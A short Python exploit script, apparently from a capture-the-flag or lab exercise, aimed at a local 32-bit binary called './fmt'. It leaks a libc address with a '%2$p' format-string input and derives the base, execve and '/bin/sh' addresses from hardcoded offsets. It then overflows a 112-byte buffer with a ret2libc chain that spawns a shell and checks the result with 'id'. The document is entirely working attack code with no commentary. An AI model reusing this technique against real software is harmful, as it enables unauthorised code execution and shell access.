#!/usr/bin/env python3
import os, pty, subprocess, re, sys, time, select

STDIN_OFF=0x2365a0; EXECVE_OFF=0xea300; BINSH_OFF=0x1cb167
RET=0x804901f

def rd(fd,t=1.0):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,4096)
            except OSError: break
            if not d: break
            out+=d
    return out

def run(k=0, argv_null=True):
    m,s=pty.openpty()
    p=subprocess.Popen(['./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
    os.close(s)
    o=rd(m,0.4); os.write(m,b'%2$p\n'); o+=rd(m,0.4)
    leak=int(re.search(rb'0x[0-9a-f]+',o).group(0),16)
    base=leak-STDIN_OFF; execve=base+EXECVE_OFF; binsh=base+BINSH_OFF
    pl=b'A'*112
    pl+=RET.to_bytes(4,'little')*k
    pl+=execve.to_bytes(4,'little')
    pl+=RET.to_bytes(4,'little')
    pl+=binsh.to_bytes(4,'little')
    pl+=(0).to_bytes(4,'little')
    pl+=(0).to_bytes(4,'little')
    pl+=b'\n'
    os.write(m,pl); after=rd(m,0.7)
    os.write(m,b'id\n'); after+=rd(m,1.0)
    os.write(m,b'echo M12345\n'); after+=rd(m,1.0)
    st=p.poll()
    print('k=%d base=%#x execve=%#x binsh=%#x poll=%s'%(k,base,execve,binsh,st))
    print('AFTER=%r'%after)
    try:p.kill()
    except:pass
    os.close(m)

for k in [int(x) for x in sys.argv[1:]] or [0]:
    run(k)
